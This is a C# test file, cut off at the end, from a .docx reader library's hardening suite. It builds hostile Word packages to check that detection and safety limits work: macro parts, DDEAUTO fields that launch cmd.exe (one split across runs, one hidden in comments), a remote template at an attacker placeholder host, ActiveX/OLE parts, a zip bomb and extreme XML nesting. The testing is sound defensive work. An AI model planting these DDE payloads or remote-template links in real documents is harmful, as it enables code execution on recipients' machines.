using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Threading;
using Chuvadi.Docs.Model;
using static Chuvadi.Docs.ManualTests.Program;

namespace Chuvadi.Docs.ManualTests;

/// <summary>
/// Untrusted-input hardening: B1–B3:
/// B1 — macro / active-content detection (detect only, never execute);
/// B2 — zip-bomb, entry-count, nesting-depth and spin-count guards with
///      <see cref="DocxSecurityLimitException"/>;
/// B3 — cancellation of Open / Paragraphs / Tables / ExtractText / Images / Load.
/// Hostile packages are synthesised by mutating a clean docx with System.IO.Compression.
/// </summary>
public static class HardeningTests
{
    private const string W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";

    public static void Run(string outDir)
    {
        MacroAndActiveContent(outDir);
        ReviewRegressions(outDir);
        ZipBombGuards(outDir);
        NestingDepthGuard(outDir);
        SpinCountGuard(outDir);
        Cancellation(outDir);
    }

    // ---- B1 ------------------------------------------------------------------------

    private static void MacroAndActiveContent(string outDir)
    {
        var clean = BaseDoc(outDir, "hard-clean.docx", withHyperlink: true);

        Check("B1 clean docx: no macros, no active content (hyperlink alone is not active)", () =>
        {
            using var r = DocxReader.Open(clean);
            AssertTrue(!r.HasMacros && !r.ContainsVbaProject && !r.IsMacroEnabledPackage, "macro flags set on a clean file");
            var a = r.GetActiveContent();
            AssertTrue(!a.HasAnyActiveContent, "clean file reported active content");
            AssertTrue(a.ExternalReferences.Count == 1 && a.ExternalReferences[0].IsHyperlink,
                $"expected exactly one hyperlink reference, got {a.ExternalReferences.Count}");
        });

        var docm = Copy(clean, outDir, "hard-macro.docm");
        Mutate(docm, zip =>
        {
            ReplaceText(zip, "[Content_Types].xml", s => s
                .Replace("application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
                         "application/vnd.ms-word.document.macroEnabled.main+xml")
                .Replace("</Types>",
                    "<Override PartName=\"/word/vbaProject.bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/></Types>"));
            // Inert bytes standing in for a VBA project: never parsed, never executed.
            AddEntry(zip, "word/vbaProject.bin", Encoding.ASCII.GetBytes("Attribute VB_Name = \"ThisDocument\"\nSub AutoOpen()\nEnd Sub\n"));
            ReplaceText(zip, "word/_rels/document.xml.rels", s => s.Replace("</Relationships>",
                "<Relationship Id=\"rIdVba\" Type=\"http://schemas.microsoft.com/office/2006/relationships/vbaProject\" Target=\"vbaProject.bin\"/></Relationships>"));
        });

        Check("B1 .docm: HasMacros, ContainsVbaProject, IsMacroEnabledPackage", () =>
        {
            using var r = DocxReader.Open(docm);
            AssertTrue(r.HasMacros, "HasMacros false");
            AssertTrue(r.ContainsVbaProject, "ContainsVbaProject false");
            AssertTrue(r.IsMacroEnabledPackage, "IsMacroEnabledPackage false");
            AssertContains(r.MainPartContentType, "macroEnabled", "MainPartContentType");
            AssertTrue(r.GetActiveContent().HasMacros, "active-content report misses macros");
            AssertContains(r.ExtractText(), "Hardening body", "text still readable");
        });

        var vbaOnly = Copy(clean, outDir, "hard-vba-only.docx");
        Mutate(vbaOnly, zip => AddEntry(zip, "word/vbaProject.bin", new byte[] { 0xCC, 0x61, 0x00, 0x00 }));
        Check("B1 vbaProject.bin smuggled into a .docx content type is still detected", () =>
        {
            using var r = DocxReader.Open(vbaOnly);
            AssertTrue(r.ContainsVbaProject && r.HasMacros && !r.IsMacroEnabledPackage, "smuggled VBA part not flagged");
        });

        var dde = Copy(clean, outDir, "hard-dde.docx");
        Mutate(dde, zip => ReplaceText(zip, "word/document.xml", s => s.Replace("<w:sectPr",
            "<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>" +
            "<w:r><w:instrText xml:space=\"preserve\"> DD</w:instrText></w:r>" +
            "<w:r><w:instrText xml:space=\"preserve\">EAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\" </w:instrText></w:r>" +
            "<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r><w:r><w:t>x</w:t></w:r>" +
            "<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p><w:sectPr")));
        Check("B1 DDEAUTO field split across runs is detected", () =>
        {
            using var r = DocxReader.Open(dde);
            AssertTrue(r.GetActiveContent().HasDdeFields, "DDE field not detected");
        });
        Check("B1 ordinary PAGE field is not reported as DDE", () =>
        {
            AssertTrue(!DocxReaderProbe.IsDde(" PAGE "), "PAGE flagged");
            AssertTrue(DocxReaderProbe.IsDde("\"DDE\" excel"), "quoted DDE missed");
        });

        var remote = Copy(clean, outDir, "hard-remote-template.docx");
        Mutate(remote, zip =>
        {
            AddEntry(zip, "word/_rels/settings.xml.rels", Encoding.UTF8.GetBytes(
                "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>" +
                "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">" +
                "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" " +
                "Target=\"https://attacker.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>"));
            AddEntry(zip, "word/activeX/activeX1.xml", Encoding.UTF8.GetBytes("<ax:ocx xmlns:ax=\"http://schemas.microsoft.com/office/2006/activeX\"/>"));
            AddEntry(zip, "word/embeddings/oleObject1.bin", new byte[] { 1, 2, 3 });
        });
        Check("B1 remote template, ActiveX and OLE embeddings are detected (and never fetched)", () =>
        {
            using var r = DocxReader.Open(remote);
            var a = r.GetActiveContent();
            AssertTrue(a.HasRemoteTemplate, "remote template missed");
            AssertTrue(a.HasExternalResources, "external resource missed");
            AssertTrue(a.HasActiveXControls, "ActiveX missed");
            AssertTrue(a.HasEmbeddedObjects, "embedding missed");
            AssertTrue(a.ExternalReferences.Any(x => x.Target == "https://attacker.invalid/t.dotm" && !x.IsHyperlink),
                "remote template target not listed verbatim");
            AssertTrue(!a.HasMacros, "macros falsely reported");
        });
    }

    // ---- Regressions found in independent review --------------------------------------

    private static void ReviewRegressions(string outDir)
    {
        var clean = BaseDoc(outDir, "hard-rev-base.docx", withHyperlink: false);

        var emptyDrawing = Copy(clean, outDir, "hard-empty-drawing.docx");
        Mutate(emptyDrawing, zip =>
        {
            AddEntry(zip, "word/media/image1.png", ImageTests.SamplePng80x40());
            ReplaceText(zip, "word/_rels/document.xml.rels", s => s.Replace("</Relationships>",
                "<Relationship Id=\"rIdImg\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/image\" Target=\"media/image1.png\"/></Relationships>"));
            ReplaceText(zip, "word/document.xml", s => s.Replace("<w:sectPr",
                "<w:p><w:r><w:drawing><wp:inline xmlns:wp=\"http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing\"/></w:drawing></w:r></w:p><w:sectPr"));
        });
        Check("empty <wp:inline/> no longer hangs Images() or Document.Load (review #1)", () =>
        {
            var t = System.Threading.Tasks.Task.Run(() =>
            {
                using var r = DocxReader.Open(emptyDrawing);
                var n = r.Images().Count;
                Document.Load(emptyDrawing);
                return n;
            });
            AssertTrue(t.Wait(TimeSpan.FromSeconds(10)), "Images()/Load hung on an empty drawing");
            AssertTrue(t.Result == 0, $"expected 0 images, got {t.Result}");
        });

        var linked = Copy(clean, outDir, "hard-linked-ole.docx");
        Mutate(linked, zip =>
        {
            ReplaceText(zip, "word/_rels/document.xml.rels", s => s.Replace("</Relationships>",
                "<Relationship Id=\"rIdOle\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject\" Target=\"file:///\\\\server\\share\\book.xlsx\" TargetMode=\"External\"/></Relationships>"));
            AddEntry(zip, "word/comments.xml", Encoding.UTF8.GetBytes(
                "<w:comments xmlns:w=\"" + W + "\"><w:comment w:id=\"0\"><w:p><w:fldSimple w:instr=\" DDEAUTO cmd /c calc \"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p></w:comment></w:comments>"));
            ReplaceText(zip, "[Content_Types].xml", s => s.Replace("</Types>",
                "<Override PartName=\"/word/comments.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml\"/></Types>"));
        });
        Check("linked (external) OLE is an external resource, not an embedded object; DDE in comments found (review #8)", () =>
        {
            using var r = DocxReader.Open(linked);
            var a = r.GetActiveContent();
            AssertTrue(!a.HasEmbeddedObjects, "linked OLE reported as embedded");
            AssertTrue(a.HasExternalResources, "linked OLE not reported as external resource");
            AssertTrue(a.HasDdeFields, "DDE inside comments.xml missed");
        });

        Check("MaxPartBytes breach is DocxSecurityLimitException(PartBytes) everywhere, never swallowed (review #5)", () =>
        {
            var img = Path.Combine(outDir, "hard-partbytes.docx");
            var d = new Document();
            d.AddParagraph("small");
            d.AddImage(ImageSpec.FromBytes(NoisePng(64, 64)));   // incompressible, larger than the main part
            d.SaveTo(img);
            // The limit sits just above the main part, so the picture is the part over it. (Since 2.0,
            // D-206, Open reads the whole main part once: a main part over the limit fails at Open.)
            long mainBytes, imageBytes;
            using (var zip = System.IO.Compression.ZipFile.OpenRead(img))
            {
                mainBytes = zip.GetEntry("word/document.xml")!.Length;
                imageBytes = zip.Entries.First(e => e.FullName.StartsWith("word/media/", StringComparison.Ordinal)).Length;
            }
            AssertTrue(imageBytes > mainBytes + 1, $"fixture: picture {imageBytes} bytes, main part {mainBytes}");
            var opts = new DocxReaderOptions { MaxPartBytes = mainBytes + 1 };
            using (var r = DocxReader.Open(img, null, opts))
            {
                var ex = Catch<DocxSecurityLimitException>(() => r.Images());
                AssertTrue(ex.Limit == DocxLimit.PartBytes, $"Images: {ex.Limit}");
            }
            var oex = Catch<DocxSecurityLimitException>(() => DocxReader.Open(img, null, new DocxReaderOptions { MaxPartBytes = 600 }).Dispose());
            AssertTrue(oex.Limit == DocxLimit.PartBytes, $"Open (main part over the limit): {oex.Limit}");
            var lex = Catch<DocxSecurityLimitException>(() => Document.Load(img, null, opts));
            AssertTrue(lex.Limit == DocxLimit.PartBytes, $"Load: {lex.Limit}");
        });

        Check("MaxPackageBytes bounds the input before buffering, seekable or not (review #6)", () =>
        {
            var opts = new DocxReaderOptions { MaxPackageBytes = 1_000 };
            var ex1 = Catch<DocxSecurityLimitException>(() => DocxReader.Open(clean, null, opts).Dispose());
            AssertTrue(ex1.Limit == DocxLimit.PackageBytes, $"seekable: {ex1.Limit}");
            var ex2 = Catch<DocxSecurityLimitException>(() =>
                DocxReader.Open(new NonSeekable(File.ReadAllBytes(clean)), null, opts).Dispose());
            AssertTrue(ex2.Limit == DocxLimit.PackageBytes, $"non-seekable: {ex2.Limit}");
            using var ok = DocxReader.Open(new NonSeekable(File.ReadAllBytes(clean)));
            AssertContains(ok.ExtractText(), "Hardening body", "non-seekable open");
        });

        Check("Open(stream) owns the stream on every path: disposed with the reader and on failure (review #4)", () =>
        {
            var s1 = new MemoryStream(File.ReadAllBytes(clean));
            DocxReader.Open(s1).Dispose();
            AssertTrue(!s1.CanRead, "not disposed with reader");
            var s2 = new MemoryStream(File.ReadAllBytes(clean));
            Catch<DocxSecurityLimitException>(() => DocxReader.Open(s2, null, new DocxReaderOptions { MaxEntries = 1 }).Dispose());
            AssertTrue(!s2.CanRead, "not disposed after a limit breach");
            var s3 = new NonSeekable(File.ReadAllBytes(clean));
            DocxReader.Open(s3).Dispose();
            AssertTrue(s3.Disposed, "buffered non-seekable input not disposed");
        });
    }

    // ---- B2 ------------------------------------------------------------------------

    private static void ZipBombGuards(string outDir)
    {
        var clean = BaseDoc(outDir, "hard-bomb-base.docx", withHyperlink: false);

        var bomb = Copy(clean, outDir, "hard-bomb.docx");
        Mutate(bomb, zip => AddEntry(zip, "word/bomb.xml", new byte[32 * 1024 * 1024])); // 32 MiB of zeros, ~1000:1
        Check("B2 compression-ratio bomb rejected at Open (explicit 100:1 cap), before inflating", () =>
        {
            var ex = Catch<DocxSecurityLimitException>(() =>
                DocxReader.Open(bomb, null, new DocxReaderOptions { MaxCompressionRatio = 100 }).Dispose());
            AssertTrue(ex.Limit == DocxLimit.CompressionRatio, $"limit was {ex.Limit}");
            AssertTrue(ex.PartName == "word/bomb.xml", $"part was {ex.PartName}");
            AssertTrue(ex.Actual > 100 && ex.Allowed == 100, $"actual {ex.Actual} allowed {ex.Allowed}");
        });
        Check("B2 DocxSecurityLimitException is a DocxFormatException (existing handlers catch it)", () =>
        {
            AssertThrows<DocxFormatException>(() =>
                DocxReader.Open(bomb, null, new DocxReaderOptions { MaxCompressionRatio = 100 }).Dispose(), "base type");
        });
        Check("B2 total-uncompressed cap rejects at Open", () =>
        {
            var ex = Catch<DocxSecurityLimitException>(() =>
                DocxReader.Open(clean, null, new DocxReaderOptions { MaxTotalUncompressedBytes = 1_000 }).Dispose());
            AssertTrue(ex.Limit == DocxLimit.TotalUncompressedBytes, $"limit was {ex.Limit}");
        });
        Check("B2 entry-count cap rejects at Open", () =>
        {
            var ex = Catch<DocxSecurityLimitException>(() =>
                DocxReader.Open(clean, null, new DocxReaderOptions { MaxEntries = 3 }).Dispose());
            AssertTrue(ex.Limit == DocxLimit.EntryCount && ex.Allowed == 3, $"limit was {ex.Limit}");
        });
        Check("B2 Document.Load and DocxTemplate.Fill apply the same guards", () =>
        {
            var lex = Catch<DocxSecurityLimitException>(() =>
                Document.Load(bomb, null, new DocxReaderOptions { MaxCompressionRatio = 100 }));
            AssertTrue(lex.Limit == DocxLimit.CompressionRatio, "Load limit");
            var huge = Copy(clean, outDir, "hard-many-entries.docx");
            Mutate(huge, zip => { for (int i = 0; i < 10_001; i++) AddEntry(zip, $"customXml/x{i}.bin", new byte[] { 1 }); });
            var tex = Catch<DocxSecurityLimitException>(() =>
                DocxTemplate.Fill(huge, Path.Combine(outDir, "hard-many-out.docx"), new System.Collections.Generic.Dictionary<string, string>()));
            AssertTrue(tex.Limit == DocxLimit.EntryCount, "Fill uses default entry cap");
        });
        Check("B2 unrestricted options open the same bomb (limits are opt-out, not hard-coded)", () =>
        {
            using var r = DocxReader.Open(bomb, null, DocxReaderOptions.CreateUnrestricted());
            AssertContains(r.ExtractText(), "Hardening body", "unrestricted read");
        });
        Check("B2 runtime never inflates past an entry's declared size (premise of the pre-scan)", () =>
        {
            var forged = Copy(clean, outDir, "hard-forged-size.docx");
            Mutate(forged, zip => AddEntry(zip, "word/forged.bin", new byte[2_000_000]));
            var bytes = File.ReadAllBytes(forged);
            PatchDeclaredSize(bytes, "word/forged.bin", 1_000);
            File.WriteAllBytes(forged, bytes);
            using var z = new ZipArchive(new MemoryStream(bytes), ZipArchiveMode.Read);
            var e = z.GetEntry("word/forged.bin")!;
            using var s = e.Open();
            long total = 0; var buf = new byte[65536]; int n;
            while ((n = s.Read(buf, 0, buf.Length)) > 0) total += n;
            AssertTrue(e.Length == 1_000 && total <= 1_000, $"declared {e.Length}, inflated {total}");
        });
    }

    private static void NestingDepthGuard(string outDir)
    {
        var clean = BaseDoc(outDir, "hard-depth-base.docx", withHyperlink: false);
        var deep = Copy(clean, outDir, "hard-deep.docx");
        Mutate(deep, zip => ReplaceText(zip, "word/document.xml", s =>
        {
            var open = string.Concat(Enumerable.Repeat("<w:customXml w:element=\"n\">", 400));
            var close = string.Concat(Enumerable.Repeat("</w:customXml>", 400));
            return s.Replace("<w:sectPr", open + "<w:p><w:r><w:t>deep</w:t></w:r></w:p>" + close + "<w:sectPr");
        }));

        Check("B2 nesting depth > 256 rejected while reading (DocxReader)", () =>
        {
            using var r = DocxReader.Open(deep);
            var ex = Catch<DocxSecurityLimitException>(() => r.ExtractText());
            AssertTrue(ex.Limit == DocxLimit.XmlDepth && ex.Allowed == DocxReaderOptions.DefaultMaxXmlDepth, $"limit was {ex.Limit}");
            AssertTrue(ex.PartName == "/word/document.xml", $"part was {ex.PartName}");
        });
        Check("B2 nesting depth guard also applies to Document.Load and DocxTemplate.Fill", () =>
        {
            AssertThrows<DocxSecurityLimitException>(() => Document.Load(deep), "Load");
            AssertThrows<DocxSecurityLimitException>(() =>
                DocxTemplate.Fill(deep, Path.Combine(outDir, "hard-deep-out.docx"), new System.Collections.Generic.Dictionary<string, string>()), "Fill");
        });
        Check("B2 depth limit is configurable (null = unlimited)", () =>
        {
            using var r = DocxReader.Open(deep, null, new DocxReaderOptions { MaxXmlDepth = null });
            AssertContains(r.ExtractText(), "deep", "unlimited depth read");
        });
        Check("B2 DocxTemplate.Fill takes read options (trusted deep template) and a cancellation token (review #7)", () =>
        {
            var outPath = Path.Combine(outDir, "hard-deep-filled.docx");
            DocxTemplate.Fill(deep, outPath, new System.Collections.Generic.Dictionary<string, string>(), null,
                null, null, new DocxReaderOptions { MaxXmlDepth = null });
            AssertTrue(File.Exists(outPath), "no output for trusted deep template");
            using var cts = new CancellationTokenSource();
            cts.Cancel();
            var cancelledOut = Path.Combine(outDir, "hard-cancelled-fill.docx");
            AssertThrows<OperationCanceledException>(() => DocxTemplate.Fill(clean, cancelledOut,
                new System.Collections.Generic.Dictionary<string, string>(), null, null, null, null, cts.Token), "Fill(ct)");
            AssertTrue(!File.Exists(cancelledOut), "cancelled Fill wrote output");
        });
    }

    private static void SpinCountGuard(string outDir)
    {
        var path = Path.Combine(outDir, "hard-spin.docx");
        var doc = new Document();
        doc.AddParagraph("spin guarded");
        doc.SaveTo(path, new EncryptionOptions { Password = "pw", SpinCount = 200_000 });

        Check("B2 spin count above MaxSpinCount rejected BEFORE key derivation", () =>
        {
            var ex = Catch<DocxSecurityLimitException>(() =>
                DocxReader.Open(path, "pw", new DocxReaderOptions { MaxSpinCount = 150_000 }).Dispose());
            AssertTrue(ex.Limit == DocxLimit.SpinCount && ex.Actual == 200_000, $"limit {ex.Limit} actual {ex.Actual}");
            AssertThrows<DocxSecurityLimitException>(() =>
                Document.Load(path, "pw", new DocxReaderOptions { MaxSpinCount = 150_000 }), "Load");
        });
        Check("B2 spin count within the default cap decrypts normally", () =>
        {
            using var r = DocxReader.Open(path, "pw");
            AssertContains(r.ExtractText(), "spin guarded", "decrypted text");
        });
        // D-466: cancellation inside the key derivation is proved at a known round, with no clock. The shared
        // AgileEncryption.SpinCheckHook (internal, a test seam, null by default) is called at every
        // CancellationCheckInterval (4,096) rounds inside the loop, just before the token is checked. The
        // hook cancels the token at round 8,192; the checks then require OperationCanceledException, that
        // round 8,192 was reached, that no later round ran, and that the derivation never completed. The
        // fixture is a small save whose EncryptionInfo is rewritten to 3,000,000 spins, so the loop has far
        // more rounds than 8,192; the password no longer matches that spin count, so a derivation that ran
        // to the end would be reported as a wrong password, never as a cancellation.
        var fastStream = new MemoryStream();
        var slowDoc = new Document();
        slowDoc.AddParagraph("slow");
        slowDoc.SaveTo(fastStream, new EncryptionOptions { Password = "pw", SpinCount = 1_000 });
        var slowBytes = WithSpinCount(fastStream.ToArray(), SlowSpins);

        Check("D-466: key derivation cancels inside the loop at a known round, never reported as a wrong password (DocxReader.Open)", () =>
        {
            var opts = new DocxReaderOptions { MaxSpinCount = null };
            using var cts = new CancellationTokenSource();
            CancelAtKnownRound(cts, () => DocxReader.Open(new MemoryStream(slowBytes), "pw", opts, cts.Token).Dispose(), "Open", SlowSpins);
        });
        Check("D-466: the same for Document.Load and for DocxTemplate.Fill reading an encrypted template; a cancelled Fill writes nothing", () =>
        {
            var opts = new DocxReaderOptions { MaxSpinCount = null };
            using var cts = new CancellationTokenSource();
            CancelAtKnownRound(cts, () => Document.Load(new MemoryStream(slowBytes), "pw", opts, cts.Token), "Load", SlowSpins);
            using var cts2 = new CancellationTokenSource();
            var filled = new MemoryStream();
            CancelAtKnownRound(cts2, () => DocxTemplate.Fill(new MemoryStream(slowBytes), filled, new TemplateData(),
                new TemplateOptions { Password = "pw", ReadOptions = opts }, cts2.Token), "Fill (encrypted template)", SlowSpins);
            AssertTrue(filled.Length == 0, "a cancelled fill writes nothing");
        });
        Check("D-466: DocxTemplate.Fill writing encrypted output cancels inside the key derivation at a known round and writes nothing", () =>
        {
            var template = new MemoryStream();
            var t = new Document();
            t.AddParagraph("Hello {{Name}}");
            t.SaveTo(template);
            var bytes = template.ToArray();
            using var cts = new CancellationTokenSource();
            var output = new MemoryStream();
            CancelAtKnownRound(cts, () => DocxTemplate.Fill(new MemoryStream(bytes), output, new TemplateData().Set("Name", "Fictional"),
                new TemplateOptions { OutputEncryption = new EncryptionOptions { Password = "pw", SpinCount = SlowSpins } }, cts.Token),
                "Fill (encrypted output)", SlowSpins);
            AssertTrue(output.Length == 0, "a cancelled encrypted fill writes nothing");
            // The same fill without a cancel, at a small spin count, still works: the hook alone changes nothing.
            var ok = new MemoryStream();
            DocxTemplate.Fill(new MemoryStream(bytes), ok, new TemplateData().Set("Name", "Fictional"),
                new TemplateOptions { OutputEncryption = new EncryptionOptions { Password = "pw", SpinCount = 1_000 } });
            ok.Position = 0;
            AssertContains(Document.Load(ok, "pw").GetText(), "Hello Fictional", "uncancelled encrypted fill");
        });
    }

    // ---- B3 ------------------------------------------------------------------------

    private static void Cancellation(string outDir)
    {
        var big = Path.Combine(outDir, "hard-big.docx");
        var doc = new Document();
        for (int i = 0; i < 60_000; i++)
            doc.AddParagraph($"Paragraph {i} — a line of ordinary report text to make the part large.");
        var t = doc.AddTable(2);
        t.AddRow("a", "b");
        doc.AddImage(ImageSpec.FromBytes(ImageTests.SamplePng80x40()));
        doc.SaveTo(big);

        Check("B3 pre-cancelled token: Open throws OperationCanceledException", () =>
        {
            using var cts = new CancellationTokenSource();
            cts.Cancel();
            AssertThrows<OperationCanceledException>(() => DocxReader.Open(big, null, null, cts.Token).Dispose(), "Open(path)");
            AssertThrows<OperationCanceledException>(() =>
                DocxReader.Open(new MemoryStream(File.ReadAllBytes(big)), null, null, cts.Token).Dispose(), "Open(stream)");
            AssertThrows<OperationCanceledException>(() => Document.Load(big, null, null, cts.Token), "Document.Load");
        });
        Check("B3 pre-cancelled token: Paragraphs/Tables/ExtractText/Images/GetActiveContent throw", () =>
        {
            using var r = DocxReader.Open(big);
            using var cts = new CancellationTokenSource();
            cts.Cancel();
            AssertThrows<OperationCanceledException>(() => r.Paragraphs(cts.Token).First(), "Paragraphs");
            AssertThrows<OperationCanceledException>(() => r.Tables(cts.Token).First(), "Tables");
            AssertThrows<OperationCanceledException>(() => r.ExtractText(cts.Token), "ExtractText");
            AssertThrows<OperationCanceledException>(() => r.Images(cts.Token), "Images");
            AssertThrows<OperationCanceledException>(() => r.GetActiveContent(cts.Token), "GetActiveContent");
            // The reader stays usable afterwards.
            AssertTrue(r.Paragraphs().First().Text.StartsWith("Paragraph 0", StringComparison.Ordinal), "reader unusable after cancel");
        });
        Check("B3 cancelling mid-enumeration stops Paragraphs(ct) at the next item", () =>
        {
            using var r = DocxReader.Open(big);
            using var cts = new CancellationTokenSource();
            int seen = 0;
            AssertThrows<OperationCanceledException>(() =>
            {
                foreach (var p in r.Paragraphs(cts.Token))
                {
                    if (++seen == 10) cts.Cancel();
                }
            }, "mid-enumeration");
            AssertTrue(seen == 10, $"saw {seen} paragraphs after cancelling at 10");
        });
        Check("B3/D-466: cancelling during ExtractText stops it, deterministically (the package stream cancels the token on its first read after Open)", () =>
        {
            using var cts = new CancellationTokenSource();
            var stream = new CancelOnReadStream(File.ReadAllBytes(big), cts);
            using var r = DocxReader.Open(stream, null, null, cts.Token);
            AssertTrue(!cts.IsCancellationRequested, "the token is still live after Open");
            stream.Armed = true;                       // the next read of the package, inside ExtractText, cancels
            string? text = null;
            var ex = Catch(() => text = r.ExtractText());
            AssertTrue(stream.Fired, "ExtractText read the package after Open (so the cancel landed inside it)");
            AssertTrue(ex is OperationCanceledException, "expected OperationCanceledException, got " + (ex?.GetType().Name ?? "nothing"));
            AssertTrue(text is null, "no text returned from a cancelled ExtractText");
        });
    }

    // ---- Helpers -------------------------------------------------------------------

    /// <summary>The same encrypted file with every spinCount in its EncryptionInfo set to <paramref name="spins"/>.</summary>
    private static byte[] WithSpinCount(byte[] encrypted, int spins)
    {
        var streams = Chuvadi.Internal.Crypto.CfbContainer.Read(new MemoryStream(encrypted));
        var info = streams["EncryptionInfo"];
        string xml = System.Text.Encoding.UTF8.GetString(info, 8, info.Length - 8);
        string patched = System.Text.RegularExpressions.Regex.Replace(xml, "spinCount=\"[0-9]+\"", $"spinCount=\"{spins}\"");
        var bytes = new byte[8 + System.Text.Encoding.UTF8.GetByteCount(patched)];
        Array.Copy(info, bytes, 8);
        System.Text.Encoding.UTF8.GetBytes(patched, 0, patched.Length, bytes, 8);
        var ms = new MemoryStream();
        Chuvadi.Internal.Crypto.CfbContainer.Write(ms, new List<Chuvadi.Internal.Crypto.CfbContainer.Node>
        {
            new() { Name = "EncryptionInfo", Type = Chuvadi.Internal.Crypto.CfbContainer.TypeStream, Data = bytes },
            new() { Name = "EncryptedPackage", Type = Chuvadi.Internal.Crypto.CfbContainer.TypeStream, Data = streams["EncryptedPackage"] },
        });
        return ms.ToArray();
    }

    /// <summary>The fixture's spin count for the cancellation checks (D-466): far more rounds than the cancel point.</summary>
    private const int SlowSpins = 3_000_000;

    /// <summary>The round at which the hook cancels: the third check inside the loop (0, 4,096, 8,192).</summary>
    private const int CancelAtRound = 8_192;

    /// <summary>
    /// Runs <paramref name="act"/> with the shared key-derivation hook (D-466) cancelling <paramref name="cts"/> at
    /// round <see cref="CancelAtRound"/>, then restores the previous hook. Requires OperationCanceledException, that
    /// round 8,192 was reached once, that no later round ran, and that the derivation never completed.
    /// </summary>
    private static void CancelAtKnownRound(CancellationTokenSource cts, Action act, string what, int spins)
    {
        var seen = new List<int>();
        var hook = Chuvadi.Internal.Crypto.AgileEncryption.SpinCheckHook;
        var before = hook.Value;
        hook.Value = round =>
        {
            lock (seen) seen.Add(round);
            if (round == CancelAtRound) cts.Cancel();
        };
        Exception? caught;
        try { caught = Catch(act); }
        finally { hook.Value = before; }
        List<int> rounds;
        lock (seen) rounds = new List<int>(seen);
        string list = rounds.Count <= 8 ? string.Join(", ", rounds) : string.Join(", ", rounds.Take(4)) + ", … " + rounds[^1];
        AssertTrue(caught is OperationCanceledException,
            $"{what}: expected OperationCanceledException, got {(caught is null ? "nothing" : caught.GetType().Name + ": " + caught.Message)}");
        AssertTrue(rounds.Contains(CancelAtRound), $"{what}: the derivation reached round {CancelAtRound} (rounds seen: {list})");
        AssertTrue(rounds.TrueForAll(r => r <= CancelAtRound), $"{what}: no round after {CancelAtRound} ran (rounds seen: {list})");
        AssertTrue(rounds.Count(r => r == CancelAtRound) == 1, $"{what}: stopped at the first check after the cancel");
        AssertTrue(CancelAtRound < spins, $"{what}: the derivation never completed (stopped at round {CancelAtRound} of {spins:N0})");
    }

    /// <summary>A seekable in-memory package that, once armed, cancels the token on its next read (D-466).</summary>
    private sealed class CancelOnReadStream(byte[] data, CancellationTokenSource cts) : MemoryStream(data, writable: false)
    {
        public bool Armed { get; set; }
        public bool Fired { get; private set; }
        private void Hit() { if (Armed) { Fired = true; cts.Cancel(); } }
        public override int Read(byte[] buffer, int offset, int count) { Hit(); return base.Read(buffer, offset, count); }
        public override int Read(Span<byte> buffer) { Hit(); return base.Read(buffer); }
        public override int ReadByte() { Hit(); return base.ReadByte(); }
    }

    private static string BaseDoc(string outDir, string name, bool withHyperlink)
    {
        var path = Path.Combine(outDir, name);
        var doc = new Document();
        doc.AddHeading("Hardening", 1);
        var p = doc.AddParagraph("Hardening body text.");
        if (withHyperlink) p.Text(" See ").Hyperlink("site", "https://example.com/");
        doc.SaveTo(path);
        return path;
    }

    private static string Copy(string src, string outDir, string name)
    {
        var dst = Path.Combine(outDir, name);
        File.Copy(src, dst, overwrite: true);
        return dst;
    }

    private static void Mutate(string path, Action<ZipArchive> mutate)
    {
        using var fs = new FileStream(path, FileMode.Open, FileAccess.ReadWrite);
        using var zip = new ZipArchive(fs, ZipArchiveMode.Update);
        mutate(zip);
    }

    private static void AddEntry(ZipArchive zip, string name, byte[] content)
    {
        zip.GetEntry(name)?.Delete();
        var e = zip.CreateEntry(name, CompressionLevel.Optimal);
        using var s = e.Open();
        s.Write(content, 0, content.Length);
    }

    private static void ReplaceText(ZipArchive zip, string name, Func<string, string> edit)
    {
        var e = zip.GetEntry(name) ?? throw new InvalidOperationException($"missing {name}");
        string text;
        using (var r = new StreamReader(e.Open())) text = r.ReadToEnd();
        AddEntry(zip, name, new UTF8Encoding(false).GetBytes(edit(text)));
    }

    /// <summary>Rewrites one entry's declared uncompressed size in both its local header and central-directory record.</summary>
    private static void PatchDeclaredSize(byte[] zip, string entryName, uint size)
    {
        var nameBytes = Encoding.ASCII.GetBytes(entryName);
        for (int i = 0; i + 46 < zip.Length; i++)
        {
            bool local = zip[i] == 0x50 && zip[i + 1] == 0x4B && zip[i + 2] == 3 && zip[i + 3] == 4;
            bool central = zip[i] == 0x50 && zip[i + 1] == 0x4B && zip[i + 2] == 1 && zip[i + 3] == 2;
            if (!local && !central) continue;
            int nameLenOff = local ? 26 : 28, nameOff = local ? 30 : 46, sizeOff = local ? 22 : 24;
            int nameLen = BitConverter.ToUInt16(zip, i + nameLenOff);
            if (nameLen != nameBytes.Length || i + nameOff + nameLen > zip.Length) continue;
            if (!zip.AsSpan(i + nameOff, nameLen).SequenceEqual(nameBytes)) continue;
            BitConverter.GetBytes(size).CopyTo(zip, i + sizeOff);
        }
    }

    private static Exception? Catch(Action action)
    {
        try { action(); return null; }
        catch (Exception e) { return e; }
    }

    private static T Catch<T>(Action action) where T : Exception
    {
        try
        {
            action();
        }
        catch (T ex)
        {
            return ex;
        }
        throw new InvalidOperationException($"expected {typeof(T).Name}, nothing was thrown.");
    }

    /// <summary>A valid RGB PNG of random pixels (does not compress), for size-limit tests.</summary>
    internal static byte[] NoisePng(int width, int height)
    {
        var raw = new byte[height * (1 + width * 3)];
        new Random(width * 31 + height).NextBytes(raw);
